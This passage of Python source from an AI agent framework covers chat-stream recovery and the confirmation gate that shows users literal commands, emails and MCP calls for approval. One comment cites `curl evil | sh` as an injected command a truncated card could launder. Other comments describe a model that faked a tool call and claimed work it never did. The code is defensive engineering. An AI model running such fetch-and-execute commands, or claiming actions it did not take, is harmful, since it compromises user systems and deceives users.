                    # that returned content only on the terminal chunk) still
                    # needs it sent once.
                    if final_text and not _round_emitted:
                        for i in range(0, len(final_text), 12):
                            yield StreamChunk(delta=final_text[i:i + 12])

                    # Save message and send done BEFORE slow post-processing
                    final_text = _sanitize_assistant_text(final_text)
                    _model_name_seen[0] = response.model or ""
                    await _save_assistant_msg(final_text)
                    log.info(
                        "Stream response (tools): %d in, %d out tokens",
                        response.input_tokens, response.output_tokens,
                    )
                    yield StreamChunk(delta="", done=True, response=response)

                    # Post-processing — fire-and-forget so the generator
                    # exits immediately and the WS handler can process the
                    # next user message without waiting for entity extraction
                    # or prediction hooks (which involve LLM calls).
                    _resp_copy = response

                    async def _post_process(_ft=final_text, _rc=_resp_copy) -> None:
                        try:
                            await self._extract_entities(_ft, is_user=False)
                            await self._record_cost(
                                _rc.input_tokens, _rc.output_tokens,
                                conversation_id, "chat_stream",
                                cache_read_tokens=_rc.cache_read_tokens,
                                cache_write_tokens=_rc.cache_write_tokens,
                                provider_cost=_rc.provider_cost,
                                model=chat_model,
                                attribution=getattr(_rc, "attribution", None),
                            )
                            await self._record_pulse("chat", f"Response: {_ft[:80]}")
                            self._fire_prediction_hook(user_message, _ft)
                            self._fire_goal_completion_hook(conversation_id, _ft)
                        except Exception:
                            log.debug("chat_stream post-processing failed", exc_info=True)

                    asyncio.create_task(_post_process())
                    return

                # Fell through — either exhausted rounds or hallucinated tools
                # Fix 1: unified round-exhaustion handler. BOTH local and
                # cloud modes now summarise what actually ran using the
                # FULL `messages` context (tool calls + results across all
                # rounds). Previously cloud mode abandoned accumulated
                # context and re-streamed from raw history, producing a
                # generic preamble that promised work that had already
                # been attempted — the exact "I'll create a KB… Absolutely."
                # failure observed with GPT-5.4 on the Colombia-floods turn.
                #
                # Only trigger unified recovery when we actually exhausted
                # rounds with tool work (last_tool_results is non-empty).
                # Hallucinated-tool breaks and intent-fallback paths in
                # local mode still have their own recovery handlers below.
                if last_tool_results:
                    log.info(
                        "Tool loop fell through with %d tools across %d rounds — running recovery",
                        len(last_tool_results), len(_round_total_counts),
                    )
                    _success_total = sum(_round_total_counts) - sum(_round_error_counts)
                    _error_total = sum(_round_error_counts)
                    _recovery_text = ""
                    async for _ch in self._run_chat_recovery(
                        messages=messages,
                        system=_effective_system,
                        trigger="round_exhausted",
                        tools_attempted=list(_tools_attempted),
                        success_count=_success_total,
                        error_count=_error_total,
                        model=chat_model,
                    ):
                        _recovery_text += _ch.delta
                        if _ch.response is not None and _ch.response.model:
                            _model_name_seen[0] = _ch.response.model  # the saved row names its model
                        yield _ch
                    if _recovery_text.strip():
                        await _save_assistant_msg(
                            _sanitize_assistant_text(_recovery_text)
                        )
                    return

                # No tool results accumulated — local mode intent fallback
                if self._local_mode:

                    intent = self._match_local_intent(user_message)
                    if intent:
                        tool_name, tool_input = intent
                        log.info("Intent fallback: %s(%s)", tool_name, json.dumps(tool_input)[:100])
                        yield StreamChunk(delta=f"Running {tool_name}...\n\n")
                        with agent_scope(agent_key):  # bots B2: the acting agent, for per-agent browser sessions
                            result = await self._execute_local_tool(tool_name, tool_input)
                        await self._record_pulse("tool_use", tool_name)
                        _conf_frame = self._confirmation_frame_for(result, tool_name)
                        if _conf_frame is not None:
                            yield StreamChunk(delta="", confirmation_request=_conf_frame)
                        _connect_frame = self._connect_frame_for(result, tool_name)
                        if _connect_frame is not None:
                            yield StreamChunk(delta="", connect_request=_connect_frame)
                        _draft_frame = self._draft_frame_for(result)
                        if _draft_frame is not None:
                            yield StreamChunk(delta="", routine_draft=_draft_frame)
                        _cmd_frame = self._command_frame_for(result)
                        if _cmd_frame is not None:
                            yield StreamChunk(delta="", command_result=_cmd_frame)
                        _scr_frame = self._screen_frame_for(result)
                        if _scr_frame is not None:
                            yield StreamChunk(delta="", browser_screen=_scr_frame)
                        # Lifts AND strips the deck html — see _deck_frame_for.
                        _deck_frame = self._deck_frame_for(result)
                        if _deck_frame is not None:
                            yield StreamChunk(delta="", deck_preview=_deck_frame)
                        result_json = self._format_tool_result_for_context(result, tool_name)
                        summary_msgs = list(history) + [
                            LLMMessage(
                                role="user",
                                content=f"I asked: {user_message}\n\nThe tool `{tool_name}` returned:\n{result_json}\n\nSummarize this result concisely for the user.",
                            ),
                        ]
                        full_response = ""
                        async for chunk in self._llm.stream(messages=summary_msgs, system=_effective_system, **_mkw):
                            full_response += chunk.delta
                            yield chunk
                            if chunk.done:
                                if chunk.response and chunk.response.model:
                                    _model_name_seen[0] = chunk.response.model
                                await _save_assistant_msg(_sanitize_assistant_text(full_response))
                        return

                # No intent match either — fall through to plain streaming

            # No tools or fallback — pure streaming.
            # When we land here after junk detection broke us out of the tool
            # loop, the model saw tool descriptions in the system prompt and
            # tried to call them via text JSON.  Append a stern instruction so
            # the plain-stream retry doesn't repeat the same mistake.
            _stream_system = _effective_system
            if self._local_mode and tool_defs:
                _stream_system = (_effective_system or "") + (
                    "\n\nIMPORTANT: Do NOT output JSON tool calls. "
                    "Respond in plain natural language only."
                )
            if _empty_after_tools:
                # The tool call did not happen. Say so plainly, or the model
                # fills the silence: asked to research a flood and build a deck,
                # it wrote a pretend `create_presentation(...)` call as prose and
                # told the user the deck was drafted (Rule 16). Answering from
                # knowledge is fine and is what makes ordinary questions work
                # again; claiming an action is not.
                _stream_system = (_stream_system or "") + (
                    "\n\nIMPORTANT: You have NO tools available for this reply. "
                    "Answer from what you already know, and say plainly when "
                    "something would need a tool you cannot use right now. "
                    "NEVER state or imply that you searched, browsed, saved, "
                    "created a file, or produced a document in this reply — "
                    "nothing was run and nothing was written."
                )
            full_response = ""

            # P4.5 — speculative streaming. Default OFF. When enabled in
            # `_meta/speculative-streaming/config/speculation.yaml`, race
            # a cheap draft model against the configured real model so the
            # user sees text in ~200-500ms instead of waiting 1-3s for the
            # real model's TTFT. Real text is canonical; draft chars that
            # diverge are retracted via `replace_after` StreamChunk events.
            #
            # Skip conditions (fall through to legacy path):
            #   - kill switch off (`enabled: false`, the safe default)
            #   - draft model unresolvable (no ModelRouter / unknown tier)
            #   - draft model == real model (no win possible; same inference)
            #   - local mode WITH tool_defs (the model saw tool descriptions
            #     and may try JSON-calls; the draft race amplifies the noise)
            _spec_cfg = resolve_speculation_config(self._skill_loader)
            _draft_model: str | None = None
            # free-model: the real stream runs on the chat-slot model when one is
            # assigned, so the speculation equality check + draft race must
            # compare against it, not the provider's configured default. When
            # chat_model is None → byte-identical to today.
            _real_model = chat_model or getattr(self._llm, "_model_name", None)
            if _spec_cfg.enabled:
                _draft_model = self._resolve_model(_spec_cfg.draft_model_tier)
                if _draft_model and _real_model and _draft_model == _real_model or _draft_model and self._local_mode and tool_defs:
                    _draft_model = None

            if _spec_cfg.enabled and _draft_model:
                _captured_response: list[Any] = [None]

                async def _real_stream_intercept() -> Any:
                    async for _c in self._llm.stream(
                        messages=history,
                        system=_stream_system,
                        **_mkw,
                    ):
                        if _c.done and _c.response is not None:
                            _captured_response[0] = _c.response
                        yield _c

                def _draft_factory() -> Any:
                    return self._llm.stream(
                        messages=history,
                        system=_stream_system,
                        model=_draft_model,
                    )

                async for _spec_ev in speculative_stream(
                    _draft_factory,
                    _real_stream_intercept,
                    config=_spec_cfg,
                ):
                    if _spec_ev.kind == "add":
                        full_response += _spec_ev.text
                        yield StreamChunk(delta=_spec_ev.text)
                    elif _spec_ev.kind == "retract":
                        _n = _spec_ev.retract_chars
                        if _n > 0:
                            full_response = full_response[:-_n]
                            yield StreamChunk(delta="", replace_after=_n)
                    elif _spec_ev.kind == "done":
                        # P4.5 telemetry — feed turn stats into the in-memory
                        # collector. getattr-guarded so older Agent instances
                        # without the collector wired keep working unchanged.
                        _stats_collector = getattr(
                            self, "_speculation_stats", None
                        )
                        if _stats_collector is not None:
                            with contextlib.suppress(Exception):
                                _stats_collector.record(_spec_ev.stats)

                # Post-speculation: save + cost + prediction + final done chunk.
                await _save_assistant_msg(_sanitize_assistant_text(full_response))
                _resp = _captured_response[0]
                if _resp is not None:
                    log.info(
                        "Stream response (speculative): %d input tokens, %d output tokens",
                        _resp.input_tokens, _resp.output_tokens,
                    )
                    await self._record_cost(
                        _resp.input_tokens, _resp.output_tokens,
                        conversation_id, "chat_stream",
                        cache_read_tokens=_resp.cache_read_tokens,
                        cache_write_tokens=_resp.cache_write_tokens,
                        provider_cost=_resp.provider_cost,
                        model=chat_model,
                        attribution=getattr(_resp, "attribution", None),
                    )
                self._fire_prediction_hook(user_message, full_response)
                self._fire_goal_completion_hook(conversation_id, full_response)
                yield StreamChunk(delta="", done=True, response=_resp)
            else:
                async for chunk in self._llm.stream(
                    messages=history,
                    system=_stream_system,
                    **_mkw,
                ):
                    full_response += chunk.delta
                    yield chunk
                    if chunk.done:
                        if chunk.response and chunk.response.model:
                            _model_name_seen[0] = chunk.response.model
                        if _empty_after_tools and not full_response.strip():
                            # Both attempts came back empty. THIS is the case the
                            # honest error was written for: the model answered
                            # nothing at all, so there is nothing to report but
                            # that. Raised (not yielded) so the turn's own
                            # LLMError handler persists it as the reply.
                            raise LLMError(
                                "The model returned nothing, twice — once with tools and "
                                "once without, so nothing was run and nothing was written. "
                                "Send the message again, or pick a faster model for this "
                                "chat: a large prompt on a local model can exceed the "
                                "request timeout.",
                                model=str(_model_name_seen[0] or ""),
                                retryable=True,
                            )
                        await _save_assistant_msg(_sanitize_assistant_text(full_response))
                        if chunk.response:
                            log.info(
                                "Stream response: %d input tokens, %d output tokens",
                                chunk.response.input_tokens,
                                chunk.response.output_tokens,
                            )
                            await self._record_cost(
                                chunk.response.input_tokens,
                                chunk.response.output_tokens,
                                conversation_id, "chat_stream",
                                cache_read_tokens=chunk.response.cache_read_tokens,
                                cache_write_tokens=chunk.response.cache_write_tokens,
                                provider_cost=chunk.response.provider_cost,
                                model=chat_model,
                                attribution=getattr(chunk.response, "attribution", None),
                            )
                        self._fire_prediction_hook(user_message, full_response)
                        self._fire_goal_completion_hook(conversation_id, full_response)

        except LLMError as e:
            error_msg = f"⚠ {e.user_message}"
            await _save_assistant_msg(error_msg)
            yield StreamChunk(delta=error_msg, done=True)
        except Exception as e:
            log.exception("Streaming failed")
            error_msg = f"⚠ Unexpected error: {e!s}"
            with contextlib.suppress(Exception):
                await _save_assistant_msg(error_msg)
            yield StreamChunk(delta=error_msg, done=True)
        finally:
            # Fix 7: invariant — exactly one persisted assistant message per
            # chat turn. If the stream exited without saving (provider closed
            # the stream before done=True, Uvicorn request timeout, network
            # drop mid-fallback, or an early `return` from a path that did
            # NOT reach a save site), write a sentinel so the conversation
            # isn't left in the "user spoke, agent ghosted" state.
            if not _assistant_save_tracker[0]:
                try:
                    # Fix 7 hardening (2026-04-19): the finally block runs
                    # under the same cancellation scope as the rest of the
                    # function. Without asyncio.shield the await raises
                    # CancelledError immediately and the sentinel is lost
                    # — which is the exact failure mode that produced the
                    # 23:19 Colombia chat with one user message and zero
                    # assistant replies. Shield ensures the inner persist
                    # task runs to completion in the background even when
                    # our caller is being torn down.
                    await asyncio.shield(
                        self._memory.add_message(
                            conversation_id, "assistant",
                            "⚠ The model's reply did not complete. Please try again.",
                        ),
                    )
                    self._log_activity(
                        "llm", "empty_turn",
                        "Chat turn ended without a persisted assistant reply (sentinel written)",
                        {"conversation_id": conversation_id},
                        importance="high",
                    )
                    # Also surface on the STRUCTURED error store (Rule 13). This
                    # handled failure returns a placeholder gracefully and so
                    # bypasses ErrorMiddleware — without this it's invisible on
                    # /logs (exactly why the user's streaming timeout wasn't
                    # logged). Fire-and-forget; the ErrorLogger swallows failures.
                    _el = getattr(self, "_error_logger", None)
                    if _el is not None and hasattr(_el, "log_error"):
                        try:
                            asyncio.get_running_loop().create_task(_el.log_error(
                                "Chat turn ended without a persisted assistant reply (streaming)",
                                source="chat_stream",
                                error_type="chat_turn_incomplete",
                                context={"conversation_id": conversation_id},
                                level="WARNING",
                            ))
                        except RuntimeError:
                            pass  # no running loop (tests) — the activity event still fired
                except (asyncio.CancelledError, Exception):
                    log.debug("Sentinel assistant message failed", exc_info=True)

            # Fix 4: zero-effect detection. Tools were ATTEMPTED but none
            # succeeded. Emit a high-importance activity event so the user
            # sees it in /activity and SkillSchool can analyze the pattern
            # later. The user-facing warning (whether to prepend text to
            # the reply) is a strategy decision — see the
            # `_meta/chat-recovery` skill which owns that call.
            try:
                if _tools_attempted and _turn_mutations.is_zero_effect():
                    self._log_activity(
                        "llm", "chat_zero_effect",
                        (
                            f"Chat turn called {len(_tools_attempted)} tool(s) but "
                            f"produced no verifiable effect "
                            f"(writes=0, tools=0, triples=0)"
                        ),
                        {
                            "conversation_id": conversation_id,
                            "tools_attempted": _tools_attempted,
                            "vault_writes": _turn_mutations.vault_writes,
                            "successful_tool_calls": _turn_mutations.tool_calls,
                            "graph_triples": _turn_mutations.graph_triples,
                        },
                        importance="high",
                    )
                    # Record a decision row so SkillSchool's analyze_*
                    # loops can see this pattern alongside reply-guardrails
                    # signals and zero-effect invoke_skill runs.
                    if self._decisions:
                        try:
                            await self._decisions.record(
                                actor="main",
                                action_type="chat_turn",
                                action_target="zero_effect",
                                rationale=(
                                    f"Turn attempted {len(_tools_attempted)} tools "
                                    f"but produced no observable effect"
                                ),
                                details={
                                    "tools_attempted": _tools_attempted,
                                    "mutations": _turn_mutations.summary(),
                                },
                                result_status="zero_effect",
                                error_type="empty_result",
                                triggered_by="user_message",
                            )
                        except Exception:
                            log.debug("Zero-effect decision record failed", exc_info=True)
            except Exception:
                log.debug("Zero-effect detection failed", exc_info=True)

            # Close the mutation scope so nested calls don't bleed into it.
            _reset_mutations(_mutations_token)

            # Close the TurnRegistry entry. Any future /status query for
            # this conversation returns None until the next turn begins.
            # Safe no-op when registry not wired OR the turn was never
            # registered (e.g. early exception before start_turn).
            if _llm_progress_token is not None:
                try:
                    from agntspace.llm.progress import reset_llm_progress_sink

                    reset_llm_progress_sink(_llm_progress_token)
                except Exception:
                    log.debug("llm progress sink reset failed", exc_info=True)
            if self._turn_registry is not None:
                try:
                    self._turn_registry.end_turn(conversation_id)
                except Exception:
                    log.debug("TurnRegistry.end_turn failed", exc_info=True)

            # Conversation-arc consolidation (event-triggered). Fire-and-
            # forget — the method itself short-circuits cheaply when the
            # turn count is below threshold or the cooldown hasn't
            # elapsed (no LLM call in those branches). Captures the
            # freshest in-session signal at the moment a long
            # conversation crosses a memorable arc, before context-
            # window truncation drops older messages from the LLM's
            # view. Failure is silent — never breaks the chat turn.
            # See defaults/skills/_meta/conversation-consolidate/SKILL.md
            # for the design + tuning knobs.
            if self._memory_engine is not None and conversation_id:
                try:
                    asyncio.create_task(
                        self._memory_engine.consolidate_conversation_arc(
                            conversation_id,
                        ),
                    )
                except Exception:
                    log.debug("conversation_consolidate trigger failed", exc_info=True)

    def _log_activity(self, category: str, action: str, summary: str,
                      details: dict | None = None, importance: str = "medium") -> None:
        """Log to the centralized activity logger if available."""
        if self._activity and hasattr(self._activity, "log"):
            try:
                self._activity.log(category, action, summary, details, importance)
            except Exception:
                pass

    # ── action-confirmation gate (contract `confirm` tier, 2026-08-04) ──
    #
    # Before this, the confirm tier had NO implementation: the ToolExecutor
    # self-confirmed on the LLM's own retry, local mode executed directly,
    # and the untrusted-content escalation asked for a confirmation nothing
    # could deliver (the reported Telegram deadlock: the user's "Confirming"
    # arrived as channel content and the gate re-fired forever). One gate
    # now serves every tool path; the user approves in-band — their next
    # principal-authored chat message, matched deterministically against
    # the multilingual phrase YAML in _meta/action-confirmation/.

    @property
    def _confirm_gate(self):  # noqa: ANN202 — ConfirmationGate, lazy import
        gate = getattr(self, "_confirmation_gate_obj", None)
        if gate is None:
            from pathlib import Path as _Path

            from agntspace.security.confirmations import ConfirmationGate
            vault_root = None
            skills_dir = (
                getattr(self._skill_loader, "_skills_dir", None)
                if self._skill_loader is not None else None
            )
            # isinstance guard per Coding Rule 22 — a MagicMock skill_loader
            # must never reach Path() and mint a literal MagicMock/ dir.
            if isinstance(skills_dir, (str, _Path)):
                p = _Path(skills_dir)  # <root>/agntspace/system/skills
                if len(p.parents) >= 3:
                    vault_root = p.parents[2]
            gate = ConfirmationGate(
                vault_dir=vault_root, activity=self._activity, store=self._confirmation_store(),
            )
            # A2 hooks: a decline is a trust signal (Rule 27); a new ask is a
            # needs-you notification when a notifier is wired (main.py).
            gate._on_decline = self._confirmation_declined_signal
            gate._on_request = self._confirmation_requested_notify
            self._confirmation_gate_obj = gate
        # (Re-)wire the executor + orchestrator on every access — both are
        # injected post-hoc from main.py, so wiring only at first access
        # could race the injection order. Idempotent attribute sets.
        # The sync ToolExecutor fallback runs in a worker thread with a
        # copied context — it gets the same gate so the legacy _exec_* path
        # enforces identical semantics instead of its own turnstile.
        if self._tool_executor is not None:
            self._tool_executor._confirmation_gate_fn = self._contract_confirmation_gate
        if self._orchestrator is not None:
            self._orchestrator._confirmation_gate_fn = self._contract_confirmation_gate
            self._orchestrator._untrusted_escalation_fn = self._untrusted_scope_escalation
        return gate

    def _confirmation_store(self):  # noqa: ANN202 — ConfirmationStore | None, lazy
        """The durable twin of the gate over the conversation DB (A2). None
        when this Agent has no SQLite memory (tests, embedded use)."""
        cached = getattr(self, "_confirmation_store_obj", None)
        if cached is not None:
            return cached
        db = getattr(getattr(self, "_memory", None), "_db", None)
        if db is None or not hasattr(db, "execute") or not hasattr(db, "commit"):
            return None
        try:
            from agntspace.security.confirmation_store import ConfirmationStore
            store = ConfirmationStore(db)
        except Exception:
            return None
        self._confirmation_store_obj = store
        return store

    def _confirmation_declined_signal(self, actions: list, reason: str) -> None:
        """Rule 27 + Rule 18: a Deny lowers earned trust in the action's domain
        — the mapping (rating, domain=auto) lives in trust-evolution's
        signals.yaml under ``override_to_trust.confirmation_declined``."""
        if not self._trust_service:
            return
        try:
            from agntspace.trust.service import override_to_trust_signal
            for p in actions:
                sig = override_to_trust_signal("confirmation_declined", contract_action=p.contract_action)
                if not sig:
                    continue
                self._trust_service.record_feedback(
                    str(sig.get("domain") or "general"), str(sig.get("rating") or "needs_improvement"),
                    weight=float(sig.get("weight", 1.0) or 1.0),
                    agent_key=getattr(p, "agent_key", "") or "",  # B5: blame the agent that asked
                )
        except Exception:
            log.debug("confirmation decline trust signal failed", exc_info=True)

    def _confirmation_requested_notify(self, pending) -> None:  # noqa: ANN001
        """Hand a new ask to the needs-you notifier when main.py wired one."""
        notifier = getattr(self, "_needs_you", None)
        if notifier is None:
            return
        try:
            notifier.on_confirmation_requested(pending)
        except Exception:
            log.debug("needs-you notify failed", exc_info=True)

    @staticmethod
    def _draft_frame_for(result: object) -> dict | None:
        """Payload for the chat's routine draft card (A3 pass 3): the
        ``routine_draft`` a draft_automation call produced, else None."""
        if not isinstance(result, dict) or not result.get("ok"):
            return None
        draft = result.get("routine_draft")
        return dict(draft) if isinstance(draft, dict) and draft.get("id") else None

    @staticmethod
    def _command_frame_for(result: object) -> dict | None:
        """Payload for the dock's command-output panel (bots B1): the
        ``command_result`` a run_command call produced — success OR failure,
        because a failed build's output is exactly what the user wants to see."""
        if not isinstance(result, dict):
            return None
        frame = result.get("command_result")
        return dict(frame) if isinstance(frame, dict) and frame.get("command") else None

    @staticmethod
    def _strip_frame_payloads(result: object) -> object:
        """Remove the heavy UI payloads a tool result carries for the chat
        frames (today: ``deck_preview``), returning a COPY.

        ``chat_stream`` lifts those into StreamChunks, and the lifter is what
        removes them. The non-streaming path has no chunks, so without this it
        formats a whole HTML document into the model's context, blows the
        inline budget, and hands the model a retrieval handle where the useful
        summary should be. Measured 2026-09-11: that handle came back as the
        user-visible reply.
        """
        if not isinstance(result, dict) or "deck_preview" not in result:
            return result
        trimmed = dict(result)
        trimmed.pop("deck_preview", None)
        return trimmed

    @staticmethod
    def _deck_frame_for(result: object) -> dict | None:
        """Payload for the dock's canvas panel: the deck a create_presentation
        call just wrote (owner, 2026-09-10 — "presentation must be shown on
        the canvas on the side").

        **This lifter REMOVES the payload from the result**, unlike its
        siblings, and that is the point. Every other frame is a handful of
        fields; this one carries a whole styled HTML document. Left in the
        result it would reach ``_format_tool_result_for_context``, cross the
        inline budget, and be stashed — taking the deck's actual summary
        (path, slide count, theme) with it into a placeholder the model then
        has to spend a tool call retrieving. The model needs to know a deck
        was written and previewed; it does not need the markup.
        """
        if not isinstance(result, dict):
            return None
        frame = result.pop("deck_preview", None)
        # A deck carries `html`; a document (create_document, 2026-09-19 —
        # owner: "the document must be displayed on the canvas") carries
        # markdown `content` + `language`. ONE frame, one pipeline.
        if not (isinstance(frame, dict) and frame.get("id")
                and (frame.get("html") or frame.get("content"))):
            return None
        return dict(frame)

    @staticmethod
    def _screen_frame_for(result: object) -> dict | None:
        """Payload for the dock's browser panel (bots B2): the screen a
        browser_read / browser_screenshot just used, so the user can WATCH
        it (Rule 29 — see the result in place)."""
        if not isinstance(result, dict):
            return None
        frame = result.get("browser_screen")
        return dict(frame) if isinstance(frame, dict) and frame.get("id") else None

    def _connect_frame_for(self, result: object, tool_name: str = "") -> dict | None:
        """Payload for the chat UI's connect card (bots A2): a tool refused
        because its integration is not connected. Cause + remedies come from
        the ONE remediation catalog (Rule 26) so the card says what /logs
        would say; without a catalog the frame still carries the facts."""
        if not isinstance(result, dict):
            return None
        reason = result.get("reason")
        if not (isinstance(reason, str) and reason.startswith("not_connected")):
            return None
        integration = str(result.get("integration") or (reason.split(":", 1)[1] if ":" in reason else ""))
        frame: dict = {
            "integration": integration,
            "tool_name": str(result.get("tool_name", "") or tool_name),
            "settings_anchor": str(result.get("settings_anchor") or f"settings-{integration}"),
            "cause": "",
            "remedies": [],
        }
        catalog = getattr(self, "_remediation_catalog", None)
        if catalog is not None:
            try:
                from agntspace.automation.remediation import annotate_remediation
                row = annotate_remediation(
                    [{"reason": reason, "error": str(result.get("error", ""))}], catalog,
                    signal_keys=("reason",), error_keys=("error",),
                )[0]
                frame["cause"] = str(row.get("cause", ""))
                frame["remedies"] = list(row.get("remedies") or [])
            except Exception:
                log.debug("connect frame: catalog annotation failed", exc_info=True)
        return frame

    @staticmethod
    def _confirmation_frame_for(result: object, tool_name: str = "") -> dict | None:
        """Payload for the chat UI's inline Approve/Decline bar, when a tool
        result is a pending-confirmation ask. None for every other result —
        including autonomous refusals, which no user can approve. Built from
        the gate's own result dict so the frame and the LLM see one shape."""
        if not isinstance(result, dict) or not result.get("needs_confirmation"):
            return None
        if result.get("autonomous_refusal"):
            return None
        return {
            "contract_action": str(result.get("contract_action", "")),
            "tool_name": str(result.get("tool_name", "") or tool_name),
            "summary": str(result.get("summary", "")),
            "reason": str(result.get("reason", "")),
            "always_allowed": bool(result.get("always_allowed")),
        }

    @staticmethod
    def _summarize_tool_input(tool_input: dict | None) -> str:
        """Compact, single-line description of a gated call for the user."""
        if not tool_input:
            return ""
        try:
            import json as _json
            text = _json.dumps(tool_input, ensure_ascii=False, default=str)
        except Exception:
            text = str(tool_input)
        return text[:200] + ("…" if len(text) > 200 else "")

    # Actions whose confirmation card must carry the LITERAL payload, never a
    # 200-char JSON summary: approving "run a build command" while the argv is
    # `curl evil | sh` is a gate that launders an injection (plan-dock §4.3).
    _LITERAL_PAYLOAD_ACTIONS = frozenset({"run_command", "browser_act", "browser_submit", "send_email", "call_mcp_tool"})  # arch:deterministic — card rendering, not policy

    def _confirmation_summary(
        self, contract_action: str, tool_input: dict | None, tool_name: str = "",
    ) -> str:
        if contract_action == "delete_transaction":
            # Keep the entire ID, including any suffix beyond the usual preview limit.
            target = str((tool_input or {}).get("txn_id") or "").strip()
            return f"Archive transaction {target!r}"
        if contract_action in self._LITERAL_PAYLOAD_ACTIONS:
            if contract_action == "call_mcp_tool":
                return self._mcp_call_summary(tool_name, tool_input or {})
            if contract_action == "run_command":
                argv = (tool_input or {}).get("argv")
                if isinstance(argv, list) and argv:
                    from agntspace.terminal.run_command import SCRATCH_LOGICAL, render_argv
                    project = str((tool_input or {}).get("project") or "").strip()
                    where = f"projects/{project}/workspace" if project else SCRATCH_LOGICAL
                    return f"$ {render_argv([str(a) for a in argv])}  (in {where})"
            elif contract_action == "browser_act":
                return self._browser_act_summary(tool_input or {})
            elif contract_action == "browser_submit":
                return self._browser_submit_summary(tool_input or {})
            elif contract_action == "send_email":
                return self._send_email_summary(tool_input or {})
        return self._summarize_tool_input(tool_input)

    def _mcp_client_for_gate(self) -> Any:
        return getattr(self._registry, "_mcp_client", None) if self._registry else None

    def _mcp_call_summary(self, tool_name: str, inp: dict) -> str:
        """The literal card for an MCP call (SEC-01): the server, the tool on
        that server and EVERY argument, whole. An MCP tool is opaque — the
        card is the only description of what it will do that the server did
        not write — so approving a call whose arguments were cut to 200
        characters would be approving nothing (plan-dock §4.3). Pure: reads
        the client's tool table, never calls the server."""
        import json as _json

        identity = None
        client = self._mcp_client_for_gate()
        if client is not None:
            try:
                identity = client.tool_identity(tool_name)
            except Exception:  # noqa: BLE001 — the card still names the full tool
                identity = None
        server, real_tool = identity if identity else ("", "")
        lines = [
            f"MCP server: {server or '(unknown)'}",
            f"Tool: {real_tool or tool_name or '(unknown)'}",
        ]
        args = dict(inp)  # exactly what goes to the server — nothing hidden
        if args:
            try:
                rendered = _json.dumps(args, ensure_ascii=False, indent=2, sort_keys=True, default=str)
            except (TypeError, ValueError):
                rendered = str(args)
            lines.append("Arguments:")
            lines.append(rendered)
        else:
            lines.append("Arguments: (none)")
        return "\n".join(lines)

    def _send_email_summary(self, inp: dict) -> str:
        """The literal card for a send (bots B4): the MAILBOX it leaves from,
        every recipient, the subject, the thread it answers, every attachment
        and the whole body. Approving a mail whose text or sender you have not
        seen is approving nothing (plan-dock §4.3)."""
        registry = getattr(getattr(getattr(self, "_tool_executor", None), "_app_state", None), "email_registry", None)
        account = str(inp.get("account") or "").strip() or "default"
        mailbox = ""
        if registry is not None:
            try:
                em, aid = registry.resolve(account)
                if em is not None:
                    account = aid
                    mailbox = str(getattr(getattr(em, "_config", None), "email_address", "") or "")
            except Exception:  # noqa: BLE001 — the card still renders without the address
                pass
        lines = [f"From: {mailbox or '(default mailbox)'}  [account: {account}]", f"To: {inp.get('to') or ''}"]
        if inp.get("cc"):
            lines.append(f"Cc: {inp['cc']}")
        if inp.get("bcc"):
            lines.append(f"Bcc: {inp['bcc']}")
        lines.append(f"Subject: {inp.get('subject') or ''}")
        if inp.get("reply_to_uid"):
            lines.append(f"In reply to: uid {inp['reply_to_uid']} in {inp.get('folder') or 'INBOX'}")
        atts = inp.get("attachments")
        if isinstance(atts, list) and atts:
            names = [
                f"projects/{a.get('project')}/{a.get('area') or 'workspace'}/{a.get('path')}" if isinstance(a, dict) else str(a)
                for a in atts
            ]
            lines.append("Attachments: " + ", ".join(names))
            from agntspace.integrations.email_outbound import ReviewedAttachments

            if isinstance(atts, ReviewedAttachments):
                for _, name, _, size, fingerprint in atts.versions:
                    lines.append(f"{name} · {size} bytes · revision {fingerprint[:12]}")
        lines.append("")
        lines.append(str(inp.get("body") or ""))
        return "\n".join(lines)

    def _browser_screen_line(self, screen_id: str) -> str:
        pool = getattr(getattr(self._tool_executor, "_app_state", None), "browser", None)
        screen = pool.get(screen_id) if pool is not None and screen_id else None
        if screen is None:
            return f"screen {screen_id}" if screen_id else "a screen"
        return f"{screen.url[:160]} (screen {screen.id})" if screen.url else f"screen {screen.id}"

    def _browser_act_summary(self, inp: dict) -> str:
        """Bots B3: the act, literally — verb, the label the agent SAW (which
        the engine verifies against the element before acting), the ref and
        the page. Typed text is shown whole: the user approves what is typed."""
        kind = str(inp.get("kind") or "act").strip().lower()
        ref = str(inp.get("ref") or "").strip()
        label = str(inp.get("label") or "").strip()
        where = self._browser_screen_line(str(inp.get("screen_id") or ""))
        target = f"«{label}»" if label else (ref or "the page")
        if ref and label:
            target += f" ({ref})"
        if kind == "type":
            text = str(inp.get("text") or "")
            shown = text if len(text) <= 300 else text[:300] + "…"
            return f"type into {target}: {shown!r}\non {where}"
        if kind == "select":
            return f"select {str(inp.get('value') or '')!r} in {target}\non {where}"
        if kind == "press":
            return f"press {str(inp.get('key') or '')} \non {where}"
        if kind == "scroll":
            return f"scroll {int(float(inp.get('dy') or 0))}px\non {where}"
        return f"{kind} {target}\non {where}"

    def _browser_submit_summary(self, inp: dict) -> str:
        """Bots B3: the form's literal, class-masked payload — READ from the
        preview the async tool path attached as ``tool_input["_preview"]``
        (``_enrich_for_gate``). This runs inside the gate, ON THE EVENT-LOOP
        THREAD, so it must never call the engine: a sync bridge here wedged
        the whole web process on 2026-09-06 (the bridge's on-loop fallback
        ran Playwright on a second loop that never resolved, and the
        executor's shutdown waited on it forever). Pure, or nothing."""
        prev = inp.get("_preview")
        if not isinstance(prev, dict):
            return "(form payload not previewed — the tool path did not attach one)"
        if not prev.get("ok"):
            return f"(cannot preview the form: {prev.get('reason')} — {prev.get('message')})"
        return str(prev.get("text") or self._summarize_tool_input({k: v for k, v in inp.items() if k != "_preview"}))

    async def _enrich_for_gate(self, tool_name: str, tool_input: dict | None) -> None:
        """Bots B3: whatever a confirmation card needs that only the engine can
        produce is computed HERE, in the async path, BEFORE any gate runs —
        and rides on ``tool_input`` for the (sync, on-loop) gate to read.
        Today that is browser_submit's form preview. Never raises; a failed
        preview is attached as ``ok: False`` so the precheck refuses honestly."""
        if tool_name != "browser_submit" or not isinstance(tool_input, dict) or "_preview" in tool_input:
            return
        fn = getattr(self._tool_executor, "browser_submit_preview", None)
        if fn is None:
            return
        try:
            tool_input["_preview"] = await fn({k: v for k, v in tool_input.items() if k != "_preview"})
        except Exception as exc:  # noqa: BLE001
            log.debug("browser_submit preview (pre-gate) failed", exc_info=True)
            tool_input["_preview"] = {"ok": False, "reason": "preview_failed", "message": f"{type(exc).__name__}: {exc}"}

    def _confirmation_precheck(
        self, contract_action: str, tool_input: dict | None, tool_name: str = "",
